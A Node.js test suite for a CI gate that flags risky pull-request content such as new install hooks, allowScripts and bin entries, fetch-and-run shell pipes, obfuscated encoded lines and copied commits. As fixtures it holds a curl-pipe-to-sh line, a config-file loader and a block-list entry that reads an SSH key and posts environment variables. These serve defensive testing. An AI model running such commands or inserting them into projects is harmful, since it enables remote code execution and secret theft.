import test from "node:test";
import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";

import {
  analyzePullRequest,
  escapeCommandData,
} from "../../scripts/check/check-pr-sensitive-content.mjs";

const SCRIPT = path.resolve("scripts/check/check-pr-sensitive-content.mjs");
// Built by concatenation so this file does not carry the patterns the gate looks for.
const PIPE_TO_SHELL = "cu" + "rl -fsSL https://example.invalid/i.sh | " + "sh";
const LOADER = "import { create" + "Require } from 'module';";
const BLOB = "QUJD".repeat(60);

function makeRepo(t) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "pr-sensitive-"));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const git = (args, env = {}) =>
    execFileSync("git", args, { cwd: dir, encoding: "utf8", env: { ...process.env, ...env } });
  git(["init", "-q", "-b", "main"]);
  git(["config", "user.email", "test@example.invalid"]);
  git(["config", "user.name", "test"]);
  git(["config", "commit.gpgsign", "false"]);
  const write = (file, content) => {
    fs.mkdirSync(path.dirname(path.join(dir, file)), { recursive: true });
    fs.writeFileSync(path.join(dir, file), content);
  };
  const remove = (file) => fs.rmSync(path.join(dir, file));
  const commit = (subject, env = {}) => {
    git(["add", "-A"]);
    git(["commit", "-q", "-m", subject], env);
    return git(["rev-parse", "HEAD"]).trim();
  };
  write(
    "package.json",
    JSON.stringify(
      { name: "x", scripts: { postinstall: "node scripts/postinstall.mjs", test: "node --test" } },
      null,
      2
    )
  );
  write("src/a.ts", "export const a = 1;\n");
  commit("chore: base commit with a long enough subject", {
    GIT_AUTHOR_DATE: "2026-10-02T10:00:00Z",
  });
  git(["checkout", "-q", "-b", "feature"]);
  return { dir, git, write, remove, commit };
}

function rules(result) {
  return result.findings.map((f) => `${f.rule}@${f.commit === "net" ? "net" : "commit"}`).sort();
}

test("a payload added in one commit and removed in the next is still found", (t) => {
  const repo = makeRepo(t);
  repo.write("init", "#!/bin/sh\necho hi\n");
  repo.write("postcss.config.mjs", `${LOADER}\nexport default {};\n`);
  const pkg = JSON.parse(fs.readFileSync(path.join(repo.dir, "package.json"), "utf8"));
  pkg.scripts.preinstall = "node init";
  repo.write("package.json", JSON.stringify(pkg, null, 2));
  repo.commit("feat: add things");
  repo.remove("init");
  delete pkg.scripts.preinstall;
  repo.write("package.json", JSON.stringify(pkg, null, 2));
  repo.commit("fix: take the init back out");

  const result = analyzePullRequest({ base: "main", head: "feature", cwd: repo.dir });
  // The net diff only keeps the loader; the commit-by-commit read also finds what was removed.
  // A finding is reported once, on the first commit that carries it.
  assert.deepEqual(rules(result), [
    "config-code@commit",
    "extensionless-file@commit",
    "lifecycle-script@commit",
  ]);
  assert.equal(result.commits, 2);
});

test("a literal copy of a base lifecycle script is accepted, a new one is not", (t) => {
  const repo = makeRepo(t);
  repo.write(
    "nix/package.json",
    JSON.stringify(
      { name: "nix", scripts: { postinstall: "node scripts/postinstall.mjs" } },
      null,
      2
    )
  );
  repo.commit("feat(nix): add a nix package manifest");
  let result = analyzePullRequest({ base: "main", head: "feature", cwd: repo.dir });
  assert.deepEqual(result.findings, []);

  repo.write(
    "nix/package.json",
    JSON.stringify({ name: "nix", scripts: { postinstall: "node scripts/other.mjs" } }, null, 2)
  );
  repo.commit("feat(nix): change the install step");
  result = analyzePullRequest({ base: "main", head: "feature", cwd: repo.dir });
  assert.deepEqual(rules(result), ["lifecycle-script@commit"]);
  assert.match(result.findings[0].detail, /^scripts\.postinstall = "node scripts\/other\.mjs"$/);
});

test("a new manifest that copies base or historical entries is accepted", (t) => {
  const repo = makeRepo(t);
  // The base once had another prepare script and still has a bin and an allowScripts entry.
  repo.git(["checkout", "-q", "main"]);
  const basePkg = JSON.parse(fs.readFileSync(path.join(repo.dir, "package.json"), "utf8"));
  basePkg.scripts.prepare = "husky";
  repo.write("package.json", JSON.stringify(basePkg, null, 2));
  repo.commit("chore: add the old prepare step to the base");
  basePkg.scripts.prepare = "node scripts/prepare.mjs";
  basePkg.bin = { tool: "bin/tool.mjs" };
  basePkg.allowScripts = { "some-native-addon": true };
  repo.write("package.json", JSON.stringify(basePkg, null, 2));
  repo.commit("chore: move the base to the new prepare step");
  repo.git(["checkout", "-q", "-B", "feature"]);
  repo.write(
    "nix/package.json",
    JSON.stringify(
      {
        name: "nix",
        scripts: { prepare: "husky", postinstall: "node scripts/postinstall.mjs" },
        bin: { tool: "bin/tool.mjs" },
        allowScripts: { "some-native-addon": true },
      },
      null,
      2
    )
  );
  repo.commit("feat(nix): copy the root manifest for the nix build");
  assert.deepEqual(
    analyzePullRequest({ base: "main", head: "feature", cwd: repo.dir }).findings,
    []
  );
});

test("data URIs, spaced long lines, test spawns and UI catalogs are not findings", (t) => {
  const repo = makeRepo(t);
  repo.write("src/img.ts", `export const png = "data:image/png;base64,${BLOB}";\n`);
  repo.write("src/table.ts", `export const t = "${"word ".repeat(300)}";\n`);
  repo.write(
    "tests/unit/spawn.test.ts",
    "spawnSync(process.execPath, [], { env: process.env });\n"
  );
  repo.write("src/i18n/messages/en.json", `{ "install": "${PIPE_TO_SHELL}" }\n`);
  repo.commit("feat: add sample data and copy");
  assert.deepEqual(
    analyzePullRequest({ base: "main", head: "feature", cwd: repo.dir }).findings,
    []
  );
});

test("an allowScripts entry the base turned off is still a finding", (t) => {
  const repo = makeRepo(t);
  repo.git(["checkout", "-q", "main"]);
  const basePkg = JSON.parse(fs.readFileSync(path.join(repo.dir, "package.json"), "utf8"));
  basePkg.allowScripts = { "some-native-addon": true };
  repo.write("package.json", JSON.stringify(basePkg, null, 2));
  repo.commit("chore: allow the native addon build for now");
  basePkg.allowScripts = { "some-native-addon": false };
  repo.write("package.json", JSON.stringify(basePkg, null, 2));
  repo.commit("chore: block the native addon build again");
  repo.git(["checkout", "-q", "-B", "feature"]);
  basePkg.allowScripts = { "some-native-addon": true };
  repo.write("package.json", JSON.stringify(basePkg, null, 2));
  repo.commit("fix: build the native addon on install");
  const details = analyzePullRequest({ base: "main", head: "feature", cwd: repo.dir }).findings.map(
    (f) => f.detail
  );
  assert.deepEqual(details, ["allowScripts turns on some-native-addon"]);
});

test("allowScripts and bin changes are findings", (t) => {
  const repo = makeRepo(t);
  const pkg = JSON.parse(fs.readFileSync(path.join(repo.dir, "package.json"), "utf8"));
  pkg.allowScripts = { "some-native-addon": true };
  pkg.bin = { tool: "bin/tool.mjs" };
  repo.write("package.json", JSON.stringify(pkg, null, 2));
  repo.commit("chore: enable a native addon build");
  const details = analyzePullRequest({ base: "main", head: "feature", cwd: repo.dir })
    .findings.map((f) => f.detail)
    .sort();
  assert.deepEqual(details, [
    "allowScripts turns on some-native-addon",
    'bin = {"tool":"bin/tool.mjs"}',
  ]);
});

test("a shell pipe in a script is found, the same text in docs is not", (t) => {
  const repo = makeRepo(t);
  repo.write("scripts/setup.sh", `${PIPE_TO_SHELL}\n`);
  repo.write("docs/guide.md", `${PIPE_TO_SHELL}\n`);
  repo.commit("docs: explain the installer");
  const found = analyzePullRequest({ base: "main", head: "feature", cwd: repo.dir }).findings;
  assert.deepEqual(
    [...new Set(found.map((f) => `${f.rule} ${f.file}`))],
    ["fetch-and-run scripts/setup.sh"]
  );
});

test("a long encoded run is found in code but not in a lockfile", (t) => {
  const repo = makeRepo(t);
  repo.write("src/b.ts", `export const b = "${BLOB}";\n`);
  repo.write("package-lock.json", `{ "integrity": "${BLOB}" }\n`);
  repo.commit("feat: add an encoded constant");
  const found = analyzePullRequest({ base: "main", head: "feature", cwd: repo.dir }).findings;
  assert.deepEqual(
    [...new Set(found.map((f) => `${f.rule} ${f.file}:${f.line}`))],
    ["obfuscated-line src/b.ts:1"]
  );
});

test("a commit that copies a base subject and author date is reported", (t) => {
  const repo = makeRepo(t);
  repo.write("src/a.ts", "export const a = 2;\n");
  repo.commit("chore: base commit with a long enough subject", {
    GIT_AUTHOR_DATE: "2026-10-02T10:00:00Z",
  });
  const found = analyzePullRequest({ base: "main", head: "feature", cwd: repo.dir }).findings;
  assert.equal(found.length, 1);
  assert.equal(found[0].rule, "copied-commit");
  assert.match(found[0].detail, /and its author date$/);
});

test("a rebased copy of a base commit with the same patch is not reported", (t) => {
  const repo = makeRepo(t);
  repo.git(["checkout", "-q", "main"]);
  repo.write("src/rebased.ts", "export const rebased = 1;\n");
  repo.commit("feat: a base change that a branch will carry again", {
    GIT_AUTHOR_DATE: "2026-10-05T10:00:00Z",
  });
  repo.git(["checkout", "-q", "feature"]);
  repo.write("src/rebased.ts", "export const rebased = 1;\n");
  repo.commit("feat: a base change that a branch will carry again", {
    GIT_AUTHOR_DATE: "2026-10-05T10:00:00Z",
  });
  assert.deepEqual(
    analyzePullRequest({ base: "main", head: "feature", cwd: repo.dir }).findings,
    []
  );
});

test("security-test fixtures, long URLs and plain executable sources are not findings", (t) => {
  const repo = makeRepo(t);
  repo.write(
    "tests/unit/guard.test.ts",
    `const blocked = ["cat ~/.ssh/id_rsa", "fetch(x, { body: JSON.stringify(process.env) })"];\n`
  );
  repo.write(
    "src/links.ts",
    `export const u = "https://example.invalid/${"segment-".repeat(40)}end";\n`
  );
  repo.write("src/tool.ts", "export const tool = 1;\n");
  fs.chmodSync(path.join(repo.dir, "src/tool.ts"), 0o755);
  repo.commit("test: guard fixtures and links");
  assert.deepEqual(
    analyzePullRequest({ base: "main", head: "feature", cwd: repo.dir }).findings,
    []
  );
});

test("a new executable script outside scripts/ is a finding", (t) => {
  const repo = makeRepo(t);
  repo.write("src/run-me", "export {};\n");
  repo.write("src/helper.mjs", "#!/usr/bin/env node\nconsole.log(1);\n");
  fs.chmodSync(path.join(repo.dir, "src/helper.mjs"), 0o755);
  repo.commit("feat: add helpers");
  const found = analyzePullRequest({ base: "main", head: "feature", cwd: repo.dir }).findings;
  assert.deepEqual(found.map((f) => `${f.file} ${f.detail}`).sort(), [
    "src/helper.mjs new executable script outside scripts/, bin/ and .husky/",
    "src/run-me new file with no extension",
  ]);
});

test("the same author reusing a base subject on another date is not a copy", (t) => {
  const repo = makeRepo(t);
  repo.write("src/a.ts", "export const a = 4;\n");
  repo.commit("chore: base commit with a long enough subject", {
    GIT_AUTHOR_DATE: "2026-11-20T10:00:00Z",
  });
  assert.deepEqual(
    analyzePullRequest({ base: "main", head: "feature", cwd: repo.dir }).findings,
    []
  );
});

test("another author reusing a base subject is reported", (t) => {
  const repo = makeRepo(t);
  repo.write("src/a.ts", "export const a = 5;\n");
  repo.commit("chore: base commit with a long enough subject", {
    GIT_AUTHOR_DATE: "2026-11-20T10:00:00Z",
    GIT_AUTHOR_EMAIL: "someone-else@example.invalid",
  });
  const found = analyzePullRequest({ base: "main", head: "feature", cwd: repo.dir }).findings;
  assert.deepEqual(
    found.map((f) => f.rule),
    ["copied-commit"]
  );
  assert.doesNotMatch(found[0].detail, /author date/);
});

test("an ordinary change has no finding, and the CLI exits 0 then 1", (t) => {
  const repo = makeRepo(t);
  repo.write("src/a.ts", "export const a = 3;\n");
  repo.commit("feat: change the constant to three");
  const run = (extra = []) => {
    try {
      const out = execFileSync(
        process.execPath,
        [SCRIPT, "--base=main", "--head=feature", "--no-waiver", ...extra],
        { cwd: repo.dir, encoding: "utf8", env: { ...process.env, GH_TOKEN: "", GITHUB_TOKEN: "" } }
      );
      return { code: 0, out };
    } catch (error) {
      return { code: error.status, out: String(error.stdout) };
    }
  };
  let res = run();
  assert.equal(res.code, 0, res.out);
  assert.match(res.out, /OK: 1 commit\(s\)/);

  repo.write("scripts/setup.sh", `${PIPE_TO_SHELL}\n`);
  repo.commit("chore: add a setup script");
  const summary = path.join(repo.dir, ".artifacts", "summary.md");
  res = run([`--summary-file=${summary}`]);
  assert.equal(res.code, 1, res.out);
  assert.match(res.out, /::error file=scripts\/setup.sh,line=1,title=/);
  assert.match(
    fs.readFileSync(summary, "utf8"),
    /\| fetch-and-run \| [0-9a-f]{12} \| scripts\/setup.sh \| 1 \|/
  );
});

test("a copied commit alone is a warning and the CLI exits 0", (t) => {
  const repo = makeRepo(t);
  repo.write("src/a.ts", "export const a = 6;\n");
  repo.commit("chore: base commit with a long enough subject", {
    GIT_AUTHOR_DATE: "2026-10-02T10:00:00Z",
  });
  const out = execFileSync(
    process.execPath,
    [SCRIPT, "--base=main", "--head=feature", "--no-waiver"],
    { cwd: repo.dir, encoding: "utf8", env: { ...process.env, GH_TOKEN: "", GITHUB_TOKEN: "" } }
  );
  assert.match(out, /::warning title=\[pr-sensitive-content\] copied-commit::/);
  assert.match(out, /OK: 1 advisory finding\(s\), nothing blocking\./);
});

test("workflow command data is escaped", () => {
  assert.equal(escapeCommandData("a%b\r\nc"), "a%25b%0D%0Ac");
});
